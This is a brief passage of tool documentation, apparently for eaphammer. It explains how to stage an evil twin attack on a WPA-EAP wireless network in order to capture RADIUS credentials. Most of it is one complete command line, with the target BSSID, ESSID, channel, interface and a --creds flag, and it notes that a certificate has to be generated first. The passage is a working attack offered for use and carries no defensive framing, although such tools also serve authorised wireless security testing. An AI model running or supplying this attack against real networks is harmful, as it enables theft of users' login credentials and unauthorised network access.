_Note: you will need to generate a certificate in order to perform this attack. Please refer to [I. x.509 Certificate Generation](https://github.com/s0lst1c3/eaphammer/wiki/I.-x.509-Certificate-Generation) for instructions on how to do this._

To steal RADIUS credentials by executing an evil twin attack against an EAP network, use the `--creds` flag as shown below.

```bash
./eaphammer --bssid 1C:7E:E5:97:79:B1 \
 --essid Example \
 --channel 2 \
 --interface wlan0 \
 --auth wpa-eap \
 --creds
```
